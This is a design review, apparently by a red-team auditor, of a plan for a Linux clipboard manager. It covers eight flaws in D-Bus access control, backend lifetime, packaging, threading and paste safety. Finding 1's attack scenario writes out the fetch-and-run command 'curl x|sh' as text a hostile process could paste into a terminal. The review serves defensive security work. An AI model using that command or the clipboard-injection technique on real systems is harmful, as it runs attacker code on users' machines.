# Red-team (Assumption Destroyer / Scope Auditor): clipd plan

Scope: plan.md + phases 01-09 (current on-disk, app id io.github.duknd.Clipd). No repo, so evidence = plan file:line + external URLs.

## Finding 1: The extension's D-Bus bridge lets any session-bus process read the clipboard and inject keystrokes
- **Severity:** Critical
- **Location:** Phase 6, "Requirements" / "Architecture"
- **Flaw:** gnome-shell exports `GetContent`, `SetContent`, `Paste(s key)` and `FocusedApp` on the session bus with no caller check. `Paste` takes a free-form string that becomes a virtual-keyboard keyval. That brings back on Wayland the exact hole Mutter refuses to open (no data-control, by design). This is not the declined "sensitive-data filtering": it is about **who** may call, not **what** gets stored.
- **Failure scenario:** Any unsandboxed user process (a malicious npm postinstall, a compromised Electron app) calls `io.github.duknd.Clipd.Shell.GetContent` in a loop to read every copy silently, or calls `Paste` / `SetContent` to put `curl x|sh\n` in the clipboard and press Ctrl+Shift+V into the focused terminal. The extension runs as gnome-shell, so nothing stops it.
- **Evidence:** phase-06-gnome-extension-and-backend.md:18-20 (methods exported, no authz), :30 (virtual keyboard `notify_keyval`), :24 ("chỉ bridge"). Plan's own validation: plan.md:60 (Mutter has no data-control, mutter#524/#1602). Third-party sources say GNOME rejects data-control as a "sandbox hole": https://github.com/aveterosystems/seam/issues/60
- **Suggested fix:** In the extension, accept calls only from the current unique-name owner of `io.github.duknd.Clipd` (watch the name with `Gio.bus_watch_name` and compare it to `invocation.get_sender()`). Change `Paste` to an enum (`ctrl-v|ctrl-shift-v|shift-insert`) and reject anything else. Push content to the daemon (signal plus a one-shot fd or file in `$XDG_RUNTIME_DIR` with mode 0600) instead of exposing a public `GetContent`. Put the threat model in phase 6.

## Finding 2: The backend is picked once per process, but the extension it depends on comes and goes within a session
- **Severity:** High
- **Location:** Phase 6, "Implementation Steps" step 2; Phase 3/7 `detect.rs`
- **Flaw:** `detect.rs` picks the backend once at startup, and the daemon lives for the whole process. The GNOME bridge is a peer that lives for one session and changes during it. (a) At login, `/etc/xdg/autostart` `clipd --daemon` races gnome-shell loading and enabling the extension. (b) Extensions that don't declare `session-modes: ["user","unlock-dialog"]` are disabled on every screen lock and re-enabled on unlock, so the `.Shell` bus name and the Super+V keybinding vanish. (c) On X11, the shell restarts (Alt+F2 r) or crashes. Nothing in the plan covers name-vanished/appeared handling, re-subscribing, or switching backend at runtime.
- **Failure scenario:** At login the daemon starts before the extension, sees no `.Shell` name, drops to the "XWayland best-effort" X11 backend and stays there all session. Native Wayland copies (gnome-text-editor, Nautilus) never reach history. Or: the user locks the screen, the bus name drops, the daemon shows "extension disabled" and swaps to X11. After unlock it never swaps back, so the history stays incomplete until the next login.
- **Evidence:** phase-06-gnome-extension-and-backend.md:42 (fallback X11 when the extension is missing), :38 (`detect.rs` static choice), :50 (only "tắt extension → báo rõ"); phase-08-packaging-and-install.md:18 (autostart `clipd --daemon`); phase-03-x11-backend.md:40 (detect skeleton). Session modes: https://gjs.guide/extensions/topics/session-modes.html, https://gjs.guide/extensions/overview/anatomy.html
- **Suggested fix:** Make the gnome backend a supervisor that holds a `bus_watch_name` on `io.github.duknd.Clipd.Shell`. On appeared: re-proxy, re-subscribe and resync the current clipboard. On vanished: keep the backend and pause, with no X11 fallback and no notification during a lock. Notify only if the name stays absent for more than N seconds after login. Decide whether the extension declares `unlock-dialog`; it probably should not, but the daemon must handle the gap.

## Finding 3: The extension install path is contradictory and breaks on first install, uninstall and upgrade
- **Severity:** High
- **Location:** Phase 6, "Risk Assessment"; Phase 8, "Requirements" / "Success Criteria" / "Risk Assessment"
- **Flaw:** (a) Phase 6 says the extension is installed system-wide in `/usr/share/gnome-shell/extensions/`. Phase 8 says it is copied per user into `~/.local/share/...` by `clipd --setup`. The two disagree, yet the plan's consistency sweep reports 0 contradictions. (b) On Wayland the running shell does not rescan extension dirs, so the `gnome-extensions enable` in setup fails with "does not exist" until the user logs out. (c) A deb/rpm/pacman uninstall cannot delete per-user copies or undo the `toggle-message-tray` gsettings change. (d) After a package upgrade the stale user copy keeps the old D-Bus interface: the plan checks only the GNOME version, never the extension-vs-daemon protocol version.
- **Failure scenario:** On a clean Ubuntu 24.04 VM the user installs the .deb and logs in. Autostart runs setup, the copy succeeds, `enable` fails, and Super+V does nothing until a second logout, so phase 8's criterion fails. Later `apt remove clipd`: the extension stays enabled in `~/.local`, Super+V calls a missing daemon, and the Super+V binding for the message tray stays removed for good. Or: v0.2 renames a D-Bus method, the old extension copy calls `Toggle` with the old signature, and the GNOME hotkey path breaks silently.
- **Evidence:** phase-06-gnome-extension-and-backend.md:54 vs phase-08-packaging-and-install.md:13,18 (contradiction); phase-08-packaging-and-install.md:19 (`enable` right after copy), :43 ("login lại → Super+V hoạt động"), :44 (uninstall leaves nothing), :47 (only the GNOME version is checked); phase-06-gnome-extension-and-backend.md:22 (gsettings mutation); plan.md:73 ("Unresolved contradictions: 0"). Rescan behavior: https://discourse.gnome.org/t/nested-gnome-shell-cannot-load-example-extension-extension-does-not-exist/18187 and https://gitlab.gnome.org/GNOME/gnome-shell/-/work_items/5080
- **Suggested fix:** Pick one install path. Either install system-wide under two UUID dirs with the right `shell-version` ranges (only one loads), or keep the per-user copy, write `enabled-extensions` via gsettings (works on the next login), and show "log out once" explicitly. Embed a `protocol-version` in `metadata.json` and have the daemon check it. Add `clipd --unsetup` (remove user extension, restore the keybinding) and document that package removal cannot clean `$HOME`. Then drop or reword phase-08:44.

## Finding 4: Without layer-shell, the .deb popup tiles and loses focus on KDE, Sway and Hyprland
- **Severity:** High
- **Location:** Phase 8, "Risk Assessment"; Phase 4, "Architecture"; Phase 1, "Risk Assessment"
- **Flaw:** The plan assumes a .deb without layer-shell "only affects non-GNOME, so it's fine". But the .deb targets Ubuntu 22.04+/Debian 12, which includes Kubuntu and Ubuntu with Sway or Hyprland, all in scope as MVP environments. Without layer-shell the popup is a plain `xdg_toplevel`. No fallback is specified: no Sway/Hyprland floating rule, and no forwarding of the `XDG_ACTIVATION_TOKEN` from the short-lived `clipd --toggle` secondary instance to the primary that presents the window.
- **Failure scenario:** On Kubuntu 24.04 with the .deb, Meta+V runs `clipd --toggle`. The secondary forwards to the primary but the activation token isn't used, so KWin's focus-stealing prevention shows the popup unfocused behind the active window, and typing goes to the editor. On Sway the 420×520 popup gets tiled and reflows the workspace on every toggle. Phase 9 tests these DEs only via VM/nested sessions, likely with source/AUR builds, so the .deb + KDE combination is never tested.
- **Evidence:** phase-08-packaging-and-install.md:48 ("không ảnh hưởng GNOME"), :24 (.deb target); phase-04-gtk4-popup-ui.md:28 (layer-shell only on KDE/wlroots, no non-layer path for them), :18 (secondary forwards to primary); phase-01-scaffold-workspace.md:53; phase-09-test-matrix-and-perf-validation.md:16,21 (matrix not tied to package format); plan.md:39 (MVP DEs).
- **Suggested fix:** Either (a) vendor and statically build gtk4-layer-shell into the .deb (it is small; check its minimum GTK version against 4.6 first), or (b) define a non-layer fallback: set the window title/app_id so the documented Sway/Hyprland `for_window`/`windowrulev2 float,center` rules match, and pass the activation token through `command-line` platform-data into `present()`. Add a ".deb on Kubuntu 24.04" row to the phase 9 matrix.

## Finding 5: Synchronous store writes and image re-encoding on the GTK main thread break the latency budget
- **Severity:** High
- **Location:** Phase 2, "Architecture"; Phase 3, "Architecture"; Phase 4, "Architecture"
- **Flaw:** The Store is a single `rusqlite::Connection` "trên main thread GTK (thao tác nhỏ)". But the work it runs is not small. Images are normalized with gdk Texture (decode plus PNG encode) in the app before going to core, then sha256 plus an atomic file write, all on the main loop. Text up to 10MB also gets FTS5 indexing through triggers. TTL purge with file unlinks also runs on the main loop. History is unlimited by decision, so the purge deletes a lot at once.
- **Failure scenario:** The user takes a 4K screenshot (a PNG over 5MB is a phase-3 success criterion). The main thread spends roughly 150-400ms decoding and re-encoding, hashing, fsyncing the WAL and renaming. If Super+V lands in that window, the popup appears well past 50ms. If a select-paste is in flight, the 40ms focus delay and the paste run late or into the wrong window. A 7d TTL purge of thousands of rows plus images stalls the UI the same way.
- **Evidence:** phase-02-core-store-and-settings.md:43-44 (main-thread sync store, app-side gdk re-encode), :65 (multi-MB text stored), :22 (unlimited items); phase-03-x11-backend.md:33 (`spawn_future_local` → `store.insert_*` on main); phase-04-gtk4-popup-ui.md:23,30 (<50ms target; purge via `timeout_add_seconds_local`); phase-05-select-and-paste-flow.md:21 (<150ms); phase-03-x11-backend.md:48.
- **Suggested fix:** Store ingest runs on one dedicated writer thread that owns the write Connection, with the main thread using a read-only WAL connection for list/search. Skip re-encoding when the source already offers `image/png` (most do), and hash the raw bytes. Run the purge on the writer thread. Add "Super+V while a 4K image is being ingested" to the phase 9 performance checks.

## Finding 6: The custom `App.Toggle` interface duplicates what GApplication already exports and has no lifecycle
- **Severity:** Medium
- **Location:** Phase 6, "Architecture" (Daemon)
- **Flaw:** GtkApplication already exports `org.gtk.Actions` (and `org.freedesktop.Application` when DBusActivatable) on `/io/github/duknd/Clipd`. An `app.toggle` action gives the same call for free. The plan instead adds a second hand-registered interface at the same path. It doesn't say when it is registered: it must happen in the `dbus_register` vfunc, before the name is acquired, and only in the primary instance. It also ships no D-Bus `.service` activation file. This duplicates state that already exists, and the lifetime is unspecified.
- **Failure scenario:** (a) If the object is registered in `startup`/`activate`, the extension's first Toggle at login can hit the name before the object exists and gets UnknownObject, which is swallowed in GJS. (b) If the daemon has crashed, Super+V on GNOME gets ServiceUnknown and does nothing. The Hyprland/Sway `exec clipd --toggle` path auto-starts the daemon, so behaviour differs per DE.
- **Evidence:** phase-06-gnome-extension-and-backend.md:32 (`register_object` on the GApplication-owned name), :21 (Toggle target path); phase-04-gtk4-popup-ui.md:18,26 (the command-line path already handles toggle and autostart); phase-08-packaging-and-install.md:18 (no `dbus-1/services` file listed). GApplication D-Bus: https://docs.gtk.org/gio/class.Application.html
- **Suggested fix:** Expose `app.toggle` as a `gio::SimpleAction`. The extension calls `org.gtk.Actions.Activate("toggle", [], {"activation-token": ...})`, or sets `DBusActivatable=true` and ships `/usr/share/dbus-1/services/io.github.duknd.Clipd.service` so a dead daemon gets activated. Delete `dbus_service.rs`.

## Finding 7: Self-echo suppression compares content hashes instead of the selection owner
- **Severity:** Medium
- **Location:** Phase 3, "Architecture"; Phase 5, "Architecture"
- **Flaw:** `last_set_hash` is written on the main thread by `select()` and read in the backend threads (the X11 watcher, the Wayland dispatch thread). The plan says nothing about ownership (Arc/atomic) or about when it is cleared. Comparing hashes also means fetching the full payload first. Every backend already knows the owner: on X11 the XFixes event's `owner` is clipd's own window, on data-control the source is clipd's own, and on GNOME the extension made the `set_owner` call. Store dedup also already bumps duplicates (phase-02:17), so the state is redundant.
- **Failure scenario:** (a) On GNOME every clipd paste triggers `ClipboardChanged`, so the daemon pulls a 5MB PNG back over D-Bus just to find out it was its own. (b) If the X11 watcher and owner share one connection or thread, `ConvertSelection` on its own selection waits for a reply that only the blocked thread can send: a deadlock. (c) The hash is never cleared, so if the user copies the same text again in another app, that real event is dropped.
- **Evidence:** phase-03-x11-backend.md:31-34 (watch → ConvertSelection; skip by hash), :17 (separate thread); phase-05-select-and-paste-flow.md:26,35 (`set` on main, "dùng chung"); phase-02-core-store-and-settings.md:17 (dedup bump already exists); phase-06-gnome-extension-and-backend.md:19,23 (signal → `GetContent`).
- **Suggested fix:** Suppress by owner identity in each backend: X11 checks `owner == own_window`, data-control checks for its own source object, and the extension skips emitting when the new owner is its own `SelectionSourceMemory`. Remove `last_set_hash` and rely on store dedup for whatever slips through.

## Finding 8: The paste flow still sends the keystroke when focus never left the popup
- **Severity:** Medium
- **Location:** Phase 5, "Architecture" / "Requirements"
- **Flaw:** `wait_focus_left(popup, 300ms)` proceeds the same way whether focus left or the timeout fired, then pastes. That breaks the plan's own invariant "không bao giờ dán nhầm vào chính popup". The plan also never checks that the target is the window that was focused before the popup opened. That window's id/app is never recorded at toggle time.
- **Failure scenario:** On GNOME Wayland the hide takes more than 300ms (compositor busy). The timeout fires and Ctrl+V goes into whatever has focus: the popup's own search entry, or the next window in the MRU stack if the original was closed while the popup was open (for example a terminal, where multi-line text runs as commands if bracketed paste is off). The 300ms and 40ms constants are only tuned later, in phase 9.
- **Evidence:** phase-05-select-and-paste-flow.md:29-32 (timeout path pastes unconditionally), :21 (never paste into the popup), :52 (tuning deferred to phase 9); phase-04-gtk4-popup-ui.md:51 (GNOME focus issues acknowledged).
- **Suggested fix:** Capture `focused_app()`/the window id when Toggle opens the popup. After the hide, paste only if focus left **and** the current focused app equals the captured one. Otherwise downgrade to `notify_copied()`. A timeout must give Unsupported, never a keystroke.

### Verification Results
- **Tier:** Standard (plan-only; no codebase)
- **Claims checked:** 8
- **Verified:** 5 | **Failed:** 2 | **Unverified:** 1
- Verified: Mutter has no data-control (consistent with plan.md:60); the shell does not rescan new extensions on Wayland (Finding 3); GApplication exports actions on its object path (Finding 6); extensions disabled on lock without `unlock-dialog` (gjs.guide, documented as opt-in since 42); gtk4-layer-shell is not packaged in Ubuntu 22.04/24.04 (consistent with plan).
- Failed: "Unresolved contradictions: 0" (plan.md:73) contradicts phase-06:54 vs phase-08:18; ".deb without layer-shell does not matter" (phase-08:48) contradicts plan.md:39 MVP scope.
- Unverified: gtk4-layer-shell minimum GTK version vs 4.6 (the README lists none).

### Scope Auditor lifetime classification
- Store/Connection: process-global, main thread → FAILED (blocking ingest; Finding 5)
- Backend selection (`detect.rs`): process-global, set once → FAILED against the session-scoped extension lifetime (Finding 2)
- `last_set_hash`: cross-thread shared, no owner or reset → FAILED (Finding 7)
- Extension install + gsettings keybinding: user-scope, outlives the package → FAILED (Finding 3)
- `App.Toggle` object: duplicates the existing GApplication action surface → FAILED (Finding 6)
- Portal token file (phase-07:22): user-scope, persists → OK given the known KDE bugs

### Unresolved questions
- Should the extension declare `unlock-dialog`? If not, how long should the daemon wait in the vanished-name grace period?
- Are .deb users on KDE/Sway/Hyprland an MVP target, or is it AUR/rpm only for those DEs?

Status: DONE
Summary: Eight findings: one Critical (an extension D-Bus API with no access check), four High covering lifetime and packaging gaps, and three Medium.
